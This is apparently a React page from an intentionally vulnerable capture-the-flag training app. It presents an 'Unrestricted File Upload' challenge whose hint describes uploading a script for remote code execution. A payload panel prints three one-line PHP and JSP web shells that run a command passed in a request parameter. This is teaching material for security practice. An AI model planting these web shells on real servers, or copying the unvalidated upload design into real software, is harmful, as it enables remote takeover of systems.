import { useState, useRef } from 'react';
import { AuthGuard } from '@/components/AuthGuard';
import { AppShell } from '@/components/layout/AppShell';
import { useUploadFile } from '@workspace/api-client-react';
import { Upload, File, CheckCircle, AlertTriangle, X } from 'lucide-react';
import { ChallengeLabel } from '@/components/ChallengeLabel';
import { FlagCapture } from '@/components/FlagCapture';
import { Button } from '@/components/ui/button';

export default function UploadPage() {
  return (
    <AuthGuard>
      <AppShell>
        <UploadContent />
      </AppShell>
    </AuthGuard>
  );
}

function UploadContent() {
  const [selectedFile, setSelectedFile] = useState<File | null>(null);
  const [dragOver, setDragOver] = useState(false);
  const [result, setResult] = useState<{ filename: string; path: string; message: string } | null>(null);
  const [flag, setFlag] = useState<string | null>(null);
  const [error, setError] = useState<string | null>(null);
  const fileInputRef = useRef<HTMLInputElement>(null);

  const uploadFile = useUploadFile();

  const handleDrop = (e: React.DragEvent) => {
    e.preventDefault();
    setDragOver(false);
    const file = e.dataTransfer.files[0];
    if (file) setSelectedFile(file);
  };

  const handleFileChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (file) setSelectedFile(file);
  };

  const handleUpload = () => {
    if (!selectedFile) return;
    setError(null);
    setResult(null);

    const fd = new FormData();
    fd.append('file', selectedFile);

    uploadFile.mutate(
      { data: fd as unknown as { file: Blob } },
      {
        onSuccess: (data) => {
          setResult({ filename: data.filename, path: data.path, message: data.message });
          if (data.flag) {
            setFlag(data.flag);
          }
        },
        onError: () => {
          setError('Upload failed. Server rejected the file.');
        },
      }
    );
  };

  const getFileIcon = (filename: string) => {
    const ext = filename.split('.').pop()?.toLowerCase();
    const dangerous = ['php', 'jsp', 'asp', 'aspx', 'py', 'rb', 'pl', 'sh', 'bash'];
    return dangerous.includes(ext ?? '') ? '⚠' : null;
  };

  return (
    <div className="p-6 max-w-3xl mx-auto space-y-6">
      <div>
        <div className="flex items-center gap-2 mb-1">
          <Upload className="w-4 h-4 text-primary" />
          <span className="text-xs text-muted-foreground tracking-widest uppercase" style={{ fontFamily: 'Space Mono, monospace' }}>
            File Upload Module
          </span>
        </div>
        <h1 className="text-xl font-bold text-foreground">Unrestricted File Upload</h1>
        <p className="text-xs text-muted-foreground mt-1">
          No validation — any file type is accepted
        </p>
      </div>

      <ChallengeLabel
        number={3}
        title="Unrestricted File Upload — Remote Code Execution Risk"
        type="FILE UPLOAD"
        hint="The server accepts any file without validating the extension or MIME type. Upload a server-side script (e.g. .php, .jsp) to the web root and execute it remotely."
      />

      {/* Upload zone */}
      <div className="border border-border rounded bg-card overflow-hidden">
        <div className="px-4 py-3 bg-muted border-b border-border">
          <span className="text-xs text-muted-foreground tracking-widest uppercase" style={{ fontFamily: 'Space Mono, monospace' }}>
            Upload Zone
          </span>
        </div>
        <div className="p-6 space-y-4">
          {/* Drop zone */}
          <div
            className={`border-2 border-dashed rounded-lg p-8 text-center transition-colors cursor-pointer ${
              dragOver
                ? 'border-primary bg-primary/5'
                : selectedFile
                ? 'border-primary/40 bg-primary/5'
                : 'border-border hover:border-primary/40 hover:bg-muted/50'
            }`}
            onDragOver={e => { e.preventDefault(); setDragOver(true); }}
            onDragLeave={() => setDragOver(false)}
            onDrop={handleDrop}
            onClick={() => fileInputRef.current?.click()}
            data-testid="upload-dropzone"
          >
            <input
              ref={fileInputRef}
              type="file"
              onChange={handleFileChange}
              className="hidden"
              data-testid="input-file"
            />

            {selectedFile ? (
              <div className="flex flex-col items-center gap-2">
                <div className="w-12 h-12 rounded border border-primary/30 bg-primary/10 flex items-center justify-center">
                  <File className="w-6 h-6 text-primary" />
                </div>
                <div className="text-sm font-medium text-foreground" data-testid="text-filename">
                  {selectedFile.name}
                  {getFileIcon(selectedFile.name) && (
                    <span className="ml-2 text-amber-400 text-xs">DANGEROUS</span>
                  )}
                </div>
                <div className="text-xs text-muted-foreground" style={{ fontFamily: 'Space Mono, monospace' }}>
                  {(selectedFile.size / 1024).toFixed(1)} KB — {selectedFile.type || 'unknown MIME'}
                </div>
                <button
                  onClick={e => { e.stopPropagation(); setSelectedFile(null); }}
                  className="text-xs text-muted-foreground hover:text-destructive flex items-center gap-1"
                  data-testid="button-remove-file"
                >
                  <X className="w-3 h-3" /> Remove
                </button>
              </div>
            ) : (
              <div className="flex flex-col items-center gap-3">
                <Upload className="w-8 h-8 text-muted-foreground" />
                <div>
                  <p className="text-sm text-foreground font-medium">Drop a file or click to browse</p>
                  <p className="text-xs text-muted-foreground mt-1">
                    Any file type accepted — no validation applied
                  </p>
                </div>
              </div>
            )}
          </div>

          <Button
            onClick={handleUpload}
            disabled={!selectedFile || uploadFile.isPending}
            className="w-full bg-primary text-primary-foreground hover:bg-primary/90"
            data-testid="button-upload"
          >
            {uploadFile.isPending ? (
              <span style={{ fontFamily: 'Space Mono, monospace' }}>Uploading...</span>
            ) : (
              'Upload File'
            )}
          </Button>

          {error && (
            <div className="flex items-center gap-2 px-3 py-2 rounded border border-destructive/30 bg-destructive/10">
              <AlertTriangle className="w-3.5 h-3.5 text-destructive" />
              <span className="text-xs text-destructive" style={{ fontFamily: 'Space Mono, monospace' }} data-testid="text-upload-error">
                {error}
              </span>
            </div>
          )}

          {result && (
            <div className="border border-primary/30 rounded bg-primary/5 p-4" data-testid="upload-result">
              <div className="flex items-start gap-2">
                <CheckCircle className="w-4 h-4 text-primary flex-shrink-0 mt-0.5" />
                <div className="flex-1 min-w-0 space-y-1">
                  <div className="text-xs font-medium text-primary">{result.message}</div>
                  <div className="space-y-1" style={{ fontFamily: 'Space Mono, monospace' }}>
                    <div className="text-xs text-muted-foreground">
                      <span className="text-foreground/60">Filename: </span>
                      <span className="text-primary">{result.filename}</span>
                    </div>
                    <div className="text-xs text-muted-foreground">
                      <span className="text-foreground/60">Server path: </span>
                      <span className="text-primary">{result.path}</span>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          )}
        </div>
      </div>

      {/* Dangerous file examples */}
      <div className="border border-border rounded bg-card p-4">
        <div className="text-xs text-muted-foreground tracking-widest uppercase mb-3" style={{ fontFamily: 'Space Mono, monospace' }}>
          Dangerous Upload Payloads
        </div>
        <div className="space-y-2">
          {[
            { ext: '.php', payload: '<?php echo shell_exec($_GET["cmd"]); ?>', desc: 'PHP webshell' },
            { ext: '.php', payload: '<?php system($_REQUEST["cmd"]); ?>', desc: 'PHP system() exec' },
            { ext: '.jsp', payload: '<%= Runtime.getRuntime().exec(request.getParameter("cmd")) %>', desc: 'JSP exec' },
          ].map(({ ext, payload, desc }) => (
            <div key={desc} className="border border-border rounded p-3 bg-background/50">
              <div className="flex items-center gap-2 mb-1">
                <span className="text-[10px] bg-destructive/10 border border-destructive/20 text-destructive px-1.5 py-0.5 rounded" style={{ fontFamily: 'Space Mono, monospace' }}>
                  {ext}
                </span>
                <span className="text-xs text-muted-foreground">{desc}</span>
              </div>
              <code className="text-xs text-primary/80 break-all" style={{ fontFamily: 'Space Mono, monospace' }}>
                {payload}
              </code>
            </div>
          ))}
        </div>
      </div>

      {flag && (
        <FlagCapture flag={flag} onDismiss={() => setFlag(null)} />
      )}
    </div>
  );
}
